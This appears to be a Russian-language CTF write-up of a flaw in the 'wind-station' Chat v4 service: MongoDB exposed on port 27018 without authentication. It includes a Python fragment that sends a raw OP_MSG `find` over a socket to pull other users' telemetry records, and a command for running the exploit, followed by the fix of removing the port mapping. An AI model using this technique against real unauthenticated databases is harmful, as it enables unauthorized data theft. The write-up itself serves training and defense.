# Уязвимость №3 — опубликованный MongoDB без аутентификации на tcp/27018

Chat v4 хранит комнаты, сообщения и журнал телеметрии в MongoDB. В
`services/wind-station/v4/docker-compose.yml` mongod поднят без каких-либо
учётных данных: нет `MONGO_INITDB_ROOT_USERNAME`/`MONGO_INITDB_ROOT_PASSWORD`
(официальный образ включает `--auth` только при их наличии), DSN чата тоже
без учёных данных (в DSN нет логина), а healthcheck — анонимный `ping`:

```yaml
  wind-station-mongo:
    image: mongo:7.0
    ...
    healthcheck:
      test: ["CMD", "mongosh", "--quiet", "--eval", "db.adminCommand('ping').ok"]
      ...
    ports:
      - "27018:27017"
```

Единственная «дыра» — последняя строка: стандартный порт mongod проброшен
наружу рядом с игровым 8080. Сервер анонимный, поэтому любой, кто достучался
до 27018, получает полный доступ ко всей базе `windchat` — без пароля.

Продуктовая поверхность, где живёт флаг, — журнал телеметрии. Цепочка
записи: `POST /api/telemetry` (`services/wind-station/v4/api/Telemetry.cs`)
пробрасывает его в чат (`/internal/telemetry`), а
`MongoStore.AddTelemetry` (`services/wind-station/v4/chat/Mongo.cs`) кладёт
документ в `windchat.telemetry`:

```csharp
string id = "t_" + Convert.ToHexString(RandomNumberGenerator.GetBytes(6)).ToLowerInvariant();
BsonDocument doc = new()
{
    ["_id"] = id,
    ["user"] = user,
    ["device"] = device,
    ["text"] = text,
    ["created"] = NowF(),
};
```

Читается журнал строго по автору: `GET /api/telemetry` →
`ListTelemetry(user)` с фильтром `{user: <автор>}`. Cross-author HTTP
пути нет — Mongo снаружи и есть единственный боковой вход. Флаг — текст
записи телеметрии, посаженный легитимным аутентифицированным
`POST /api/telemetry`.

## Эксплуатация

1. Публичный `flag_id` даёт точные `_id` записей: `{"ids": ["t_xxxxxxxx", ...]}`.

2. На `<host>:27018` открывается сырой TCP-сокет. Никакого `pymongo` не
   нужно — сплойт сам кодирует BSON (string/int32/doc/array) и кадр OP_MSG
   (opcode 2013, flagBits 0, одна секция вида body):

   ```python
   cmd = {
       "find": "telemetry",
       "filter": {"_id": {"$in": ["t_xxxxxxxx", ...]}},
       "limit": len(ids) + 10,
       "$db": "windchat",
   }
   body = struct.pack("<i", 0) + b"\x00" + enc_doc(cmd)
   header = struct.pack("<iiii", 16 + len(body), 1337, 0, 2013)
   sock.sendall(header + body)
   ```

3. Из ответа парсится `cursor.firstBatch` — документы лежат как есть,
   включая `user`, `device` и `text`.

4. Из поля `text` каждого документа вынимается `<флаг>`.

Это единственный эксплойт v4, который трогает не игровой порт: 27018
вместо 8080 (как gRPC-сплойт во v2). Через HTTP он бы не прошёл — api
никогда не покажет чужую телеметрию.

## Защита

Однострочное исправление — убрать проброс порта у
`wind-station-mongo` в `docker-compose.yml`:

```yaml
    ports:
      - "27018:27017"
```

Чату этого хватает: он ходит в mongod по имени сервиса внутри compose-сети
(`mongodb://wind-station-mongo:27017/windchat`), наружу порт не нужен.
Сервис после правки продолжает набирать 101 — чекер работает только через
8080, а `get` читает журнал глазами самой жертвы по легитимному
`GET /api/telemetry`. Более «взрослый» вариант — вернуть аутентификацию:
задать `MONGO_INITDB_ROOT_*` и прописать креды в `WS_MONGO_URI`, но для
зачистки атаки достаточно удалить `ports:`.

## Эксплойт

`sploits/wind-station/v4/exploit_v3.py` — stdlib-only, рукописный OP_MSG +
минимальный BSON-кодек, `find` по `windchat.telemetry` с фильтром по `_id`:

```sh
python3 sploits/wind-station/v4/exploit_v3.py <host> '{"ids":["t_xxxxxxxx"]}'
```
